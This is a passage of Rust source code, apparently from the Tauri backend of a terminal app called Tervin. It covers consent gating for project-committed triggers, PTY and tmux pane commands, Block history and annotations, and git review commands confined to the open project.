/// are empty and the counts here say what would have been in them — the numbers rather
/// than the command lines, so the renderer has something to say and nothing to submit.
/// The lines themselves are in the `.tervin/` panel, beside the pattern that fires them
/// and the one control that changes this answer.
///
/// Mirrored by `api.TriggerFired` in TypeScript, which is checked by nothing but this
/// doc comment and the tests below — a renamed key here compiles.
fn withheld_payload(
    consent: &crate::state::Consent,
    trigger: &block_engine::Trigger,
) -> Option<serde_json::Value> {
    let reason = match consent {
        crate::state::Consent::Given { .. } => return None,
        crate::state::Consent::Unasked => "unasked",
        // Told apart from never having answered, because they read differently to
        // somebody who has approved this directory once already and is watching a
        // trigger they enabled stop working.
        crate::state::Consent::Stale { .. } => "stale",
    };
    let run = trigger.run_commands().len();
    let threads = trigger.thread_starts().len();
    if run == 0 && threads == 0 {
        return None;
    }
    Some(serde_json::json!({ "reason": reason, "run": run, "startThread": threads }))
}

/// Build the event one match produces.
///
/// `project_consent` gates the two actions that leave the pane, and only for a trigger
/// marked as coming from `.tervin/`: a committed trigger arrives with `git clone` from
/// somebody the user has not met, and the same argument that stops a committed workflow
/// from running unasked stops this. It is read at *dispatch* rather than when the
/// trigger was loaded, which is what makes a `git pull` that rewrites `triggers.toml`
/// turn its command off without a restart — see `AppState::project_consent`.
///
/// Not read at all for a trigger the user wrote in Settings, whose actions have nothing
/// to do with any project's directory.
#[allow(
    clippy::too_many_arguments,
    reason = "every argument is one field of `BlockEvent::TriggerFired`, which the one \
              caller has already destructured; a struct here would be that variant \
              written a second time and kept in step by hand"
)]
fn trigger_fired_payload(
    triggers: &block_engine::trigger::CompiledTriggers,
    project_consent: crate::state::Consent,
    pane_id: &PaneId,
    block_id: Option<&BlockId>,
    matched: &block_engine::Trigger,
    project: Option<&block_engine::ProjectRead>,
    line: Option<u32>,
    text: &str,
    note_match: impl FnOnce() -> usize,
) -> serde_json::Value {
    let trigger_id = matched.id.as_str();
    let trigger_name = matched.name.as_str();
    // A project's trigger is the one that matched, whatever is at its id now: the set may
    // be another project's by the time this is read (#471). One from Settings asks for
    // nothing the set in force no longer asks for under its id.
    let project_trigger = matched.source == block_engine::TriggerSource::Project;
    let now = triggers
        .trigger_by_id(trigger_id)
        .filter(|t| t.source == block_engine::TriggerSource::Global);
    let withheld = project_trigger
        .then(|| withheld_payload(&project_consent, matched))
        .flatten();
    // The whole of the gate: a withheld match carries no command and no prompt, so
    // there is nothing for the renderer to put to Tervin Rules and nothing for it to
    // attach. Emptying the lists rather than tagging them is deliberate — a flag the
    // renderer had to remember to read would be one it could forget to.
    let run: Vec<&str> = match (withheld.is_some(), project_trigger) {
        (true, _) => Vec::new(),
        (false, true) => matched.run_commands(),
        (false, false) => now
            .filter(|now| now.run_commands() == matched.run_commands())
            .map(|_| matched.run_commands())
            .unwrap_or_default(),
    };
    let threads = match (withheld.is_some(), project_trigger) {
        (true, _) => Vec::new(),
        (false, true) => matched.thread_starts(),
        (false, false) => now
            .filter(|now| now.thread_starts() == matched.thread_starts())
            .map(|_| matched.thread_starts())
            .unwrap_or_default(),
    };
    let notify = if project_trigger {
        matched.notifies()
    } else {
        now.is_some_and(|t| t.notifies())
    };
    let start_thread: Vec<serde_json::Value> = threads
        .into_iter()
        .map(|start| {
            serde_json::json!({
                "prompt": start.prompt,
                "attachOutput": start.attach_output,
            })
        })
        .collect();
    // What the write or the launch carrying this out hands back, so the host can ask
    // again whether it may: see `AppState::match_refusal`.
    let matched_number = (!run.is_empty() || !start_thread.is_empty()).then(note_match);

    serde_json::json!({
        "paneId": pane_id.as_str(),
        "blockId": block_id.map(|id| id.as_str()),
        "triggerId": trigger_id,
        "triggerName": trigger_name,
        "line": line,
        "text": text,
        // Read for `run`'s reason, and *not* gated by `withheld`: saying so runs nothing
        // and sends nothing, so a committed trigger that asked to say so says so under
        // every answer about its directory. A trigger the user deleted mid-match asks
        // for nothing, including this.
        "notify": notify,
        "run": run,
        "startThread": start_thread,
        // Present and null for the ordinary match, so the renderer branches on a value
        // rather than on a key that may or may not be there.
        "withheld": withheld,
        "match": matched_number,
        // Beside the id, because a project trigger's id is its place in a file and every
        // project's first trigger has the same one (#491).
        "project": project.filter(|_| project_trigger).map(|read| read.key.as_str()),
    })
}

/// What the UI is told when a pane's view of its shell changes.
///
/// Flat, and with each state's own fields, so a consumer reads one shape rather
/// than unwrapping a tagged union it has to keep in step with Rust.
///
/// The two names for a destination are kept apart on purpose. `target` is the
/// token a person typed, which is a claim; `configuredTarget` is what
/// `~/.ssh/config` says that alias means, which is a claim by a file. Neither is
/// an observation of a machine, and neither may be shown where `host` is shown —
/// `host` comes from OSC 7, from a shell that is actually running.
fn integration_payload(pane_id: &PaneId, state: &PaneIntegration) -> serde_json::Value {
    // Resolved here rather than in the Block engine, which has no business reading
    // the user's SSH config, and behind a seam so the shape below can be asserted
    // against a config that is not this machine's — `SshConfig::load` reads the
    // developer's own `~/.ssh/config`, and a test written against that would be
    // asserting their infrastructure.
    integration_payload_with(pane_id, state, |alias| {
        session_manager::SshConfig::load()
            .get(alias)
            .map(|host| host.target())
    })
}

fn integration_payload_with(
    pane_id: &PaneId,
    state: &PaneIntegration,
    configured_target: impl Fn(&str) -> Option<String>,
) -> serde_json::Value {
    let (label, env, command) = match state {
        PaneIntegration::Reporting { host } => {
            return serde_json::json!({
                "paneId": pane_id.as_str(),
                "state": "reporting",
                "host": host,
            });
        }
        // Flat like `reporting` above, and for the same reason: there is no nested
        // environment here, because nothing took the prompt anywhere. What there is
        // instead is which mark stopped arriving, which is the whole of what the
        // renderer branches on — the two absences cost different things and are said
        // in different sentences.
        PaneIntegration::Partial { missing, host } => {
            return serde_json::json!({
                "paneId": pane_id.as_str(),
                "state": "partial",
                "missing": missing,
                "host": host,
            });
        }
        PaneIntegration::Entered { env, command } => ("entered", env, command),
        PaneIntegration::Unreported { env, command } => ("unreported", env, command),
    };

    // Only for an alias the config actually names — an invented expansion would be
    // worse than none. One small file read, on entering an SSH session rather than
    // per chunk, which is why it can sit on the pump thread the ordering above
    // depends on.
    let configured = match env.kind {
        NestedKind::Ssh => env.target.as_deref().and_then(configured_target),
        _ => None,
    };

    serde_json::json!({
        "paneId": pane_id.as_str(),
        "state": label,
        "kind": env.kind,
        "target": env.target,
        "configuredTarget": configured,
        "shell": env.shell,
        "command": command,
    })
}

/// The code of a refusal from [`AppState::match_refusal`], which `lib/steprunner.ts` and
/// `lib/triggers.ts` know.
const TRIGGER_WITHHELD: &str = "trigger_withheld";

/// Refuse what a trigger's match asked for where it may not be done any more.
fn match_may(
    state: &AppState,
    trigger_match: Option<usize>,
    act: crate::state::MatchAct,
) -> Result<()> {
    match trigger_match.and_then(|number| state.match_refusal(number, act)) {
        Some(reason) => Err(CommandError::new(TRIGGER_WITHHELD, reason)),
        None => Ok(()),
    }
}

/// [`match_may`], at the moment the action is carried out: counted by the loop guard, which
/// refuses it, by the same code and so in the rail, once the trigger fires itself again.
fn match_acts(
    state: &AppState,
    trigger_match: Option<usize>,
    act: crate::state::MatchAct,
) -> Result<()> {
    match_may(state, trigger_match, act)?;
    match trigger_match.and_then(|number| state.count_match_action(number)) {
        Some(reason) => Err(CommandError::new(TRIGGER_WITHHELD, reason)),
        None => Ok(()),
    }
}

/// Send user input to a pane.
///
/// Deliberately synchronous: this is on the keystroke path. Routed through
/// [`AppState::pane_write`], the single door that asks the tmux control-mode host
/// before the PTY registry — which is why a control-mode pane needed no write path
/// of its own in the UI.
///
/// Being that single door is also why the ledger's one observation of a renderer-side
/// dispatch is here. `lib/steprunner.ts` submits a trigger's step through `writeToPane`,
/// which is this command, and until those bytes are seen the gate's answer is only an
/// answer — see [`crate::origin`] for why an allow is not a dispatch. It is after the
/// write and only on success: a write that failed sent nothing, and a dispatch filed for
/// it would be waiting to name whatever the user ran next.
///
/// `origin` is the dispatch these bytes are, as the gate's answer named it. Absent, as it is
/// for a keystroke, the write is nobody's but the person's. `trigger_match` is the match
/// that asked for them, as `trigger://fired` numbered it, which may not ask any more.
#[tauri::command]
pub fn pty_write(
    state: State<'_, Arc<AppState>>,
    pane_id: String,
    data: Vec<u8>,
    origin: Option<u64>,
    trigger_match: Option<usize>,
) -> Result<()> {
    let pane = PaneId::from_external(pane_id);
    match_acts(&state, trigger_match, crate::state::MatchAct::Run)?;
    // The dispatch reaches the pane before the bytes do, so a command that ends before the
    // write returns is still its own (#306).
    state
        .origins
        .write_in_order(pane.as_str(), origin, || state.pane_write(&pane, &data))
        .map_err(|e| CommandError::new("pty_write", e))
}

/// The step runner's write of dispatch `origin` was followed by a Block for another command
/// (#666), so the Block that would have claimed it is recorded as unresolved. See
/// [`crate::origin::PendingOrigins::not_run`].
#[tauri::command]
pub fn pty_write_not_run(state: State<'_, Arc<AppState>>, origin: u64) {
    state.origins.not_run(origin);
}

#[tauri::command]
pub fn pty_resize(
    state: State<'_, Arc<AppState>>,
    pane_id: String,
    cols: u16,
    rows: u16,
) -> Result<()> {
    state
        .pane_resize(&PaneId::from_external(pane_id), cols, rows)
        .map_err(|e| CommandError::new("pty_resize", e))
}

#[tauri::command]
pub fn pty_close(state: State<'_, Arc<AppState>>, pane_id: String) -> Result<()> {
    let id = PaneId::from_external(pane_id);
    state.panes.write().remove(&id);
    // The builder is gone, so no end will be reported for a command still running here.
    state.blocks.pane_closed(id.as_str());
    state
        .pane_close(&id)
        .map_err(|e| CommandError::new("pty_close", e))
}

// ============================================================ tmux control mode

/// Attach to a tmux session in control mode: a tab per window, a split per pane.
///
/// Returns the whole mapping in one payload so the UI builds the layout from a
/// single consistent read. On the blocking pool because an attach is a round trip
/// to the tmux server, with a ten-second ceiling behind it.
#[tauri::command]
pub async fn tmux_cc_attach(
    state: State<'_, Arc<AppState>>,
    app: AppHandle,
    session: String,
    cols: u16,
    rows: u16,
) -> Result<crate::tmux_cc::AttachedSession> {
    let state = state.inner().clone();
    blocking(move || {
        // Everything the tmux side does on its own — a window renamed, a window
        // closed, the stream ending — crosses to the window as one event whose
        // payload names its kind. JSON is fine here: these are parsed protocol
        // facts, never terminal bytes, which travel on the per-pane channel.
        let events: crate::tmux_cc::CcEventSink = Arc::new(move |event| {
            let _ = app.emit("tmuxcc://event", &event);
        });
        state
            .tmux_cc
            .attach(&session, cols, rows, events)
            .map_err(|e| CommandError::new("tmux_cc_attach", e))
    })
    .await
}

/// Bind where one control-mode pane's bytes go.
///
/// The first thing the channel receives is the pane's current screen (a
/// `capture-pane` taken on the stream, so nothing between it and the live output is
/// lost or doubled), then the live bytes. Raw on the channel, exactly as
/// `pty_spawn`'s output is: terminal bytes never become JSON.
#[tauri::command]
pub async fn tmux_cc_open_pane(
    state: State<'_, Arc<AppState>>,
    pane_id: String,
    on_output: Channel<InvokeResponseBody>,
) -> Result<()> {
    let state = state.inner().clone();
    blocking(move || {
        let sink: crate::tmux_cc::ByteSink = Arc::new(move |bytes: &[u8]| {
            let _ = on_output.send(InvokeResponseBody::Raw(bytes.to_vec()));
        });
        match state.tmux_cc.open_pane(&pane_id, sink) {
            Ok(true) => Ok(()),
            Ok(false) => Err(CommandError::new(
                "tmux_cc_open_pane",
                "this pane is not part of a live control-mode connection",
            )),
            Err(e) => Err(CommandError::new("tmux_cc_open_pane", e)),
        }
    })
    .await
}

/// Detach one control-mode connection. The session and everything in it keeps
/// running under the tmux server; the panes hear about it through the `ended`
/// event, which follows on the stream itself.
#[tauri::command]
pub async fn tmux_cc_detach(state: State<'_, Arc<AppState>>, connection_id: String) -> Result<()> {
    let state = state.inner().clone();
    blocking(move || {
        state
            .tmux_cc
            .detach(&connection_id)
            .map_err(|e| CommandError::new("tmux_cc_detach", e))
    })
    .await
}

// ============================================================ blocks

#[tauri::command]
pub async fn blocks_query(
    state: State<'_, Arc<AppState>>,
    filter: BlockFilter,
) -> Result<Vec<BlockSummary>> {
    let store = state.store.clone();
    blocking(move || store.query_blocks(&filter).map_err(CommandError::from)).await
}

#[tauri::command]
pub async fn block_get(
    state: State<'_, Arc<AppState>>,
    block_id: String,
) -> Result<Option<block_engine::Block>> {
    let store = state.store.clone();
    let id = BlockId::from_external(block_id);
    blocking(move || store.get_block(&id).map_err(CommandError::from)).await
}

/// Full raw output, including anything that spilled to disk.
#[tauri::command]
/// A Block's full output, as a reader would see it.
///
/// Escape sequences come off here rather than in the interface, with the same
/// routine the preview and the search index already use — three views of one
/// output that have to agree, and previously did not. Handing the bytes over
/// untouched put the terminal's own bookkeeping in front of the user: zsh's
/// partial-line marker and a window-title sequence rendered as `[1m[7m%[27m`,
/// which is not output they produced and not something they can act on.
pub async fn block_output(state: State<'_, Arc<AppState>>, block_id: String) -> Result<String> {
    let store = state.store.clone();
    let id = BlockId::from_external(block_id);
    blocking(move || {
        let bytes = store.read_full_output(&id).map_err(CommandError::from)?;
        Ok(block_engine::parse::strip_ansi(&String::from_utf8_lossy(
            &bytes,
        )))
    })
    .await
}

#[tauri::command]
pub async fn block_set_bookmark(
    state: State<'_, Arc<AppState>>,
    block_id: String,
    bookmarked: bool,
) -> Result<()> {
    let store = state.store.clone();
    let id = BlockId::from_external(block_id);
    blocking(move || {
        store
            .set_bookmark(&id, bookmarked)
            .map_err(CommandError::from)
    })
    .await
}

#[tauri::command]
pub async fn block_set_tags(
    state: State<'_, Arc<AppState>>,
    block_id: String,
    tags: Vec<String>,
) -> Result<()> {
    let store = state.store.clone();
    let id = BlockId::from_external(block_id);
    blocking(move || store.set_tags(&id, &tags).map_err(CommandError::from)).await
}

#[tauri::command]
pub async fn block_set_note(
    state: State<'_, Arc<AppState>>,
    block_id: String,
    note: Option<String>,
) -> Result<()> {
    let store = state.store.clone();
    let id = BlockId::from_external(block_id);
    blocking(move || {
        store
            .set_note(&id, note.as_deref())
            .map_err(CommandError::from)
    })
    .await
}

#[tauri::command]
pub async fn block_tags_all(state: State<'_, Arc<AppState>>) -> Result<Vec<String>> {
    let store = state.store.clone();
    blocking(move || store.all_tags().map_err(CommandError::from)).await
}

/// The machines Blocks have been recorded on, most recent first.
///
/// The vocabulary History builds its host filter from. It comes from what was
/// recorded rather than from the SSH config: a host in `~/.ssh/config` that nothing
/// has ever run on would be a filter with no answer behind it.
#[tauri::command]
pub async fn block_hosts_all(state: State<'_, Arc<AppState>>) -> Result<Vec<String>> {
    let store = state.store.clone();
    blocking(move || store.all_hosts().map_err(CommandError::from)).await
}

/// The branches Blocks have been recorded on, most recent first.
///
/// Deliberately not [`git_branches`], which lists what the repository has now. Work done
/// on a branch outlives the branch, and the branch somebody comes back looking for is
/// very often one that was merged and deleted — so this reads what was recorded. It also
/// answers for a workspace that is not in a repository at all, where `git branch` has
/// nothing to say and history still does.
#[tauri::command]
pub async fn block_branches_all(state: State<'_, Arc<AppState>>) -> Result<Vec<String>> {
    let store = state.store.clone();
    blocking(move || store.all_branches().map_err(CommandError::from)).await
}

/// The agent runtimes that have actually produced events, most recent first.
///
/// From the event stream rather than from the profile registry, for the reason the
/// honesty rule gives: a runtime that is installed and configured has not been observed
/// working, and offering it as a filter would be a control with no answer behind it.
#[tauri::command]
pub async fn block_agents_all(state: State<'_, Arc<AppState>>) -> Result<Vec<String>> {
    let store = state.store.clone();
    blocking(move || store.all_agents().map_err(CommandError::from)).await
}

/// Attach a note to a range of lines in a Block's output.
///
/// The lines are 1-based and inclusive, counted over what [`block_output`] returned —
/// the same text the panel drew, escape sequences already off. There is deliberately no
/// counterpart for a region of live scrollback: the reason a Block's output can carry an
/// anchor and a pane cannot is written out on `Store::add_annotation`.
///
/// Returns nothing, though the store hands back the row it wrote. The panel re-reads the
/// list instead, so what it draws is what the database holds rather than what the write
/// said it would hold — the same reason the note field re-queries rather than trusting
/// its own draft.
#[tauri::command]
pub async fn annotation_add(
    state: State<'_, Arc<AppState>>,
    block_id: String,
    first_line: u32,
    last_line: u32,
    text: String,
) -> Result<()> {
    let store = state.store.clone();
    let id = BlockId::from_external(block_id);
    blocking(move || {
        store
            .add_annotation(&id, first_line, last_line, &text)
            .map(|_| ())
            .map_err(CommandError::from)
    })
    .await
}

/// Every annotation on a Block, in the order they appear in its output.
#[tauri::command]
pub async fn annotation_list(
    state: State<'_, Arc<AppState>>,
    block_id: String,
) -> Result<Vec<block_engine::Annotation>> {
    let store = state.store.clone();
    let id = BlockId::from_external(block_id);
    blocking(move || store.annotations_for(&id).map_err(CommandError::from)).await
}

/// Forget one annotation. The Block and its output are untouched.
#[tauri::command]
pub async fn annotation_remove(state: State<'_, Arc<AppState>>, id: String) -> Result<()> {
    let store = state.store.clone();
    blocking(move || store.remove_annotation(&id).map_err(CommandError::from)).await
}

// ============================================================ git

#[tauri::command]
pub async fn git_status(
    state: State<'_, Arc<AppState>>,
    path: Option<String>,
) -> Result<Option<RepoStatus>> {
    let git = state.git.clone();
    let root = state.project_root();
    let worktrees = state.worktree_roots();
    blocking(move || status_of(&git, path, &root, &worktrees)).await
}

/// All of [`git_status`] but the state lookup, so a test drives what the command runs
/// rather than a second copy of it.
pub fn status_of(
    git: &git_service::GitService,
    requested: Option<String>,
    project_root: &Path,
    thread_worktrees: &[PathBuf],
) -> Result<Option<RepoStatus>> {
    // `path` selects the directory git is asked about, and git will report whichever
    // repository encloses it — including one that has nothing to do with the open
    // project. This is the only `git_*` argument git itself does not bound.
    let dir = confined_to_project(requested, project_root, thread_worktrees)?;
    let Some(repo) = git.repo_root(&dir) else {
        return Ok(None);
    };
    git.status(&repo).map(Some).map_err(CommandError::from)
}

/// Who git would attribute a commit in this directory to.
///
/// Confined the way [`git_status`]'s directory is, and by the same call: `path` is the one
/// argument git itself does not bound, so a request naming somewhere outside the open
/// project is refused here rather than answered about a repository that has nothing to do
/// with the window. Absent `path` means the project root, which is what every caller asks
/// for today.
///
/// Never an error for a directory with no identity in it: [`git_service::identity`] answers
/// `None` for both fields, and the interface draws nothing rather than a name it invented.
#[tauri::command]
pub async fn git_identity(
    state: State<'_, Arc<AppState>>,
    path: Option<String>,
) -> Result<git_service::Identity> {
    let root = state.project_root();
    let worktrees = state.worktree_roots();
    blocking(move || {
        let dir = confined_to_project(path, &root, &worktrees)?;
        Ok(git_service::identity::identity(&dir))
    })
    .await
}

/// The directory Review reads, given one already confined to the project or a Thread's worktree.
///
/// A worktree is a checkout of the whole repository, so a directory in one is narrowed to
/// the open project's place in it: asked about from its top, Review would show and apply what
/// lies outside the project (#672). The place is the project's, not where the Thread started,
/// which can be above or below it. A directory beside it, or one that is gone from the
/// checkout, is refused rather than widened to the whole.
pub fn review_dir(dir: PathBuf, project: &Path, worktrees: &[ThreadWorktree]) -> Result<PathBuf> {
    let outside = || {
        CommandError::new(
            "outside_project",
            format!("{} is outside the open project.", dir.display()),
        )
    };
    for worktree in worktrees {
        let Ok(top) = worktree.path.canonicalize() else {
            continue;
        };
        if !dir.starts_with(&top) {
            continue;
        }
        // shortcut: a checkout of a repository the project is not inside (one nested in the
        // project, or the project switched elsewhere) is read whole, as before.
        let Some(within) = relative_within(project, &worktree.repo) else {
            return Ok(dir);
        };
        let scope = top.join(within);
        if dir.starts_with(&scope) {
            return Ok(dir);
        }
        if scope.starts_with(&dir) {
            return scope.canonicalize().map_err(|_| outside());
        }
        return Err(outside());
    }
    Ok(dir)
}

fn review_root(
    requested: Option<String>,
    project: &Path,
    threads: &[ThreadWorktree],
) -> Result<PathBuf> {
    let roots: Vec<PathBuf> = threads.iter().map(|t| t.path.clone()).collect();
    review_dir(
        confined_to_project(requested, project, &roots)?,
        project,
        threads,
    )
}

/// Review names files from the repository top even when the project starts below it.
fn review_scope(git: &git_service::GitService, dir: &Path) -> Result<Option<(PathBuf, String)>> {
    let Some(repo) = git.repo_root(dir) else {
        return Ok(None);
    };
    let dir = dir.canonicalize()?;
    let within = dir.strip_prefix(repo.canonicalize()?).map_err(|_| {
        CommandError::new(
            "outside_project",
            "The project is outside the repository's working tree.",
        )
    })?;
    let within = within
        .iter()
        .map(|part| part.to_str())
        .collect::<Option<Vec<_>>>()
        .ok_or("The project path is not UTF-8.")?
        .join("/");
    Ok(Some((repo, within)))
}

fn within_scope(within: &str, path: &str) -> Result<()> {
    let file = Path::new(path);
    // `components` skips an interior `.`, so check the spelling git will receive too.
    if path
        .split(std::path::is_separator)
        .any(|part| matches!(part, "" | "."))
        || file
            .components()
            .any(|part| !matches!(part, Component::Normal(_)))
        || !file.starts_with(within)
    {
        return Err(CommandError::new(
            "outside_project",
            "That path is outside the open project.",
        ));
    }
    Ok(())
}

/// How many untracked files [`git_diff`] reads before it stops.
///
/// One `git diff --no-index` subprocess per file, so this is a bound on spawns rather
/// than on bytes: a worktree someone unpacked an archive into would otherwise start
/// thousands of them before Review drew anything. Two hundred is far past the point
/// where the changed-file tree stops being something a person reads — the inspector's
/// footer gives up at twelve and points here — and nothing is unreachable beyond it,
/// because asking for one path still answers for any untracked file in the project.
const UNTRACKED_DIFF_LIMIT: usize = 200;

#[tauri::command]
pub async fn git_diff(
    state: State<'_, Arc<AppState>>,
    mode: DiffMode,
    path: Option<String>,
    root: Option<String>,
) -> Result<Vec<FileDiff>> {
    let git = state.git.clone();
    let project = state.project_root();
    let threads = state.thread_worktrees();
    blocking(move || {
        let dir = review_root(root, &project, &threads)?;
        review_diff(&git, &dir, mode, path)
    })
    .await
}

/// All of [`git_diff`] after the confinement, so a test drives real repositories.
pub fn review_diff(
    git: &git_service::GitService,
    dir: &Path,
    mode: DiffMode,
    path: Option<String>,
) -> Result<Vec<FileDiff>> {
    let Some((repo, within)) = review_scope(git, dir)? else {
        return Ok(Vec::new());
    };
    // An untracked file is uncommitted, and every one of `git diff`'s three modes is
    // blind to it — so the two scopes that claim to cover uncommitted work say so
    // with the files in them. `Staged` is left alone: a file in the index is tracked
    // by definition, and adding untracked ones there would make the scope a lie in
    // the other direction.
    let untracked = !matches!(mode, DiffMode::Staged);
    match path {
        Some(p) => {
            within_scope(&within, &p)?;
            let tracked = git.diff_file(&repo, mode, &p).map_err(CommandError::from)?;
            match tracked {
                Some(diff) => Ok(vec![diff]),
                // No tracked change under that path. It is either untracked — the
                // route the inspector's changed-file footer takes, which promises
                // this exact file rather than whichever one Review had open — or it
                // has no change at all, and then this is empty and says so.
                None if untracked => Ok(git
                    .diff_untracked(&repo, &p)
                    .map_err(CommandError::from)?
                    .into_iter()
                    .collect()),
                None => Ok(Vec::new()),
            }
        }
        None => {
            let mut diffs = git.diff(&repo, mode, &within).map_err(CommandError::from)?;
            if untracked {
                diffs.extend(
                    git.diff_untracked_all(&repo, UNTRACKED_DIFF_LIMIT, &within)
                        .map_err(CommandError::from)?,
                );
            }
            Ok(diffs)
        }
    }
}

#[tauri::command]
pub async fn git_branches(state: State<'_, Arc<AppState>>) -> Result<Vec<git_service::Branch>> {
    let git = state.git.clone();
    let root = state.project_root();
    blocking(move || match git.repo_root(&root) {
        Some(repo) => git.branches(&repo).map_err(CommandError::from),
        None => Ok(Vec::new()),
    })
    .await
}

/// The trailer Tervin writes into commits it makes itself.
///
/// Every reader of the log passes it so `Commit::external` means the same thing
/// everywhere: a second spelling of this string would mark half the commits in one
/// surface and none of them in another, and both would look correct.
const TERVIN_COMMIT_MARKER: &str = "Tervin-Session:";

#[tauri::command]
pub async fn git_log(
    state: State<'_, Arc<AppState>>,
    limit: usize,
) -> Result<Vec<git_service::Commit>> {
    let git = state.git.clone();
    let root = state.project_root();
    blocking(move || match git.repo_root(&root) {
        // Commits Tervin did not make are marked so agent and external work is
        // never presented as the user's own.
        Some(repo) => git
            .log(&repo, limit.min(500), Some(TERVIN_COMMIT_MARKER))
            .map_err(CommandError::from),
        None => Ok(Vec::new()),
    })
    .await
}

#[tauri::command]
pub async fn git_stage(state: State<'_, Arc<AppState>>, paths: Vec<String>) -> Result<()> {
    let git = state.git.clone();
    let root = state.project_root();
    blocking(move || match git.repo_root(&root) {
        Some(repo) => git.stage(&repo, &paths).map_err(CommandError::from),
        None => Err(CommandError::new("no_repo", "Not a git repository.")),
    })
    .await
}

#[tauri::command]
pub async fn git_unstage(state: State<'_, Arc<AppState>>, paths: Vec<String>) -> Result<()> {
    let git = state.git.clone();
    let root = state.project_root();
    blocking(move || match git.repo_root(&root) {
        Some(repo) => git.unstage(&repo, &paths).map_err(CommandError::from),
        None => Err(CommandError::new("no_repo", "Not a git repository.")),
    })
    .await
}

/// Apply or revert selected hunks, each named by its [`git_service::Hunk::digest`].
///
/// The file's diff is read again and every digest must name a hunk of it, or nothing is
/// applied and the answer is `diff_changed`: a digest binds the file's whole content on
/// both sides, so this refuses any file that changed since Review drew it (#156).
///
/// Reverting is a destructive edit to the working tree. It is gated by a confirmation in
/// Review and by `confined_to_project`, and deliberately **not** by Tervin Rules: the
/// classifier's subject is a command line, and this is a patch this process derived from
/// a diff it had just read. Nothing here produces a `RiskAssessment`, requests an
/// approval, or writes an audit row — grep the body for `rules|risk|approv|classify` and
/// this comment is the only match.
#[tauri::command]
pub async fn git_apply_hunks(
    state: State<'_, Arc<AppState>>,
    path: String,
    mode: DiffMode,
    hunks: Vec<String>,
    reverse: bool,
    cached: bool,
    root: Option<String>,
) -> Result<()> {
    let git = state.git.clone();
    let project = state.project_root();
    let threads = state.thread_worktrees();
    blocking(move || {
        // The same checkout the diff was read from. Staging a hunk against the project
        // tree because that is where this command used to look would apply an agent's
        // change to a file it never edited — the failure worth spending an argument on,
        // because git would accept it whenever the two trees are close enough.
        let dir = review_root(root, &project, &threads)?;
        let Some((repo, within)) = review_scope(&git, &dir)? else {
            return Err(CommandError::new("no_repo", "Not a git repository."));
        };
        within_scope(&within, &path)?;
        let diff = git
            .diff_file(&repo, mode, &path)
            .map_err(CommandError::from)?
            .ok_or_else(|| CommandError::new("no_diff", "That file has no diff any more."))?;
        let selected = diff.select(&hunks).ok_or_else(|| {
            CommandError::new(
                "diff_changed",
                "The file changed after Review read it, so nothing was applied.",
            )
        })?;
        let patch = diff.patch_for_hunks(&selected, reverse).ok_or_else(|| {
            if selected.is_empty() {
                CommandError::new("no_hunks", "No applicable hunks were selected.")
            } else {
                CommandError::new(
                    "whole_file",
                    "This change also renames or copies the file, which one hunk cannot carry. Accept or reject the whole file.",
                )
            }
        })?;
        // A Reject edits the working tree, which the unstaged and whole diffs end at (#589).
        if reverse && !cached && mode != DiffMode::Staged {
            return git
                .reject_hunks(&repo, &diff, &selected, &patch)
                .map_err(CommandError::from);
        }
        git.apply_patch(&repo, &patch, reverse, cached)
            .map_err(CommandError::from)
    })
    .await
}

/// One Thread's claim on one file, ready to be read out in a sentence.
#[derive(Debug, Clone, Serialize)]
pub struct ThreadClaim {
    pub thread_id: String,
    pub runtime_id: String,
    /// The runtime's own name where this build knows it, and the runtime id where it
    /// does not. An adapter registered after this list was built is named by its key
    /// rather than by a guess at what it calls itself.
    pub runtime_name: String,
    /// RFC3339, when Tervin recorded the change.
    pub ts: String,
    /// The key of the Task on this project's board whose Thread this is, if one is.
    pub task_key: Option<String>,
    /// The Role that Task holds now: its current assignment, not who made the change.
    pub role_name: Option<String>,
    pub role_colour: Option<String>,
}

/// Who changed one file, and who else did.
#[derive(Debug, Clone, Serialize)]
pub struct PathAttribution {
    /// Repository-relative, which is how `git diff` names files and therefore how
    /// Review does.
    pub path: String,
    /// The Thread that changed it most recently.
    pub author: ThreadClaim,
    /// Every other Thread that also changed it, newest first.
    ///
    /// Non-empty is the overlap §4.1 asks to be surfaced. Tervin shows it and stops
    /// there: nothing here merges, resolves, or ranks two agents' work.
    pub also: Vec<ThreadClaim>,
}

/// How many recorded file changes attribution reads.
///
/// A bound on rows, not on answers — a `patch.applied` for twenty files is one row.
/// Two thousand covers a working day of several agents editing steadily, and the cost
/// of the query is one indexed scan of `events` by kind; the alternative, a window in
/// days, would make attribution disappear from a file nobody had touched for a while,
/// which is exactly when someone asks who changed it.
const ATTRIBUTION_EVENTS: usize = 2000;

/// Which Thread changed each file Review can show, and who else changed it.
///
/// Two limits are real and are stated wherever this is rendered rather than left in a
/// comment. Attribution is **file-level**: `patch.applied` carries no line ranges, so
/// "the same file" is derivable and "the same region" is not. And a change with no
/// `file.changed` or `patch.applied` behind it — an agent editing through a shell
/// command, a Tier 3 pane — has no author here, rather than being handed to whichever
/// Thread happened to be running.
///
/// `root` answers *which tree*, and it has to, because a Thread working in a worktree
/// of its own records paths that are under no part of the project checkout: with the
/// project root as the only frame, every claim an isolated Thread ever made was
/// dropped by [`repo_relative`] and every file in Review read "no Thread reported
/// changing this file". It is confined the same way [`git_status`]'s directory is —
/// the project, or a worktree this process cut and still holds.
#[tauri::command]
pub async fn review_attribution(
    state: State<'_, Arc<AppState>>,
    root: Option<String>,
) -> Result<Vec<PathAttribution>> {
    let store = state.store.clone();
    let board = state.work.clone();
    let git = state.git.clone();
    let project = state.project_root();
    let worktrees = state.worktree_roots();
    // Resolved before the hop onto the blocking pool: the registry is a lock in this
    // process, and holding it across a thread boundary would put every Thread launch
    // behind a Review refresh.
    let names = runtime_display_names(&state.agents.read());
    let running = crate::work::running_names(&state.threads);
    blocking(move || {
        let dir = confined_to_project(root, &project, &worktrees)?;
        // Review shows one working tree, so a repository is what makes any of these
        // claims addressable. Without one there is no diff to attribute.
        let Some(repo) = git.repo_root(&dir) else {
            return Ok(Vec::new());
        };
        let rows = store
            .file_attributions(ATTRIBUTION_EVENTS)
            .map_err(CommandError::from)?;
        let mut claims = attribute_paths(&repo, rows, &names, &running);
        let key = crate::work::project_key(&project);
        let tasks = board
            .tasks(&tervin_work::TaskFilter {
                project_root: Some(key.clone()),
                include_archived: true,
                ..Default::default()
            })
            .map_err(|e| CommandError::new("board_unreadable", e))?;
        let roles = board
            .roles(&key)
            .map_err(|e| CommandError::new("board_unreadable", e))?;
        name_claims_by_task(&mut claims, &tasks, &roles);
        Ok(claims)
    })
    .await
}

/// Which files more than one live checkout of this project changed (spec 013 US1). It takes
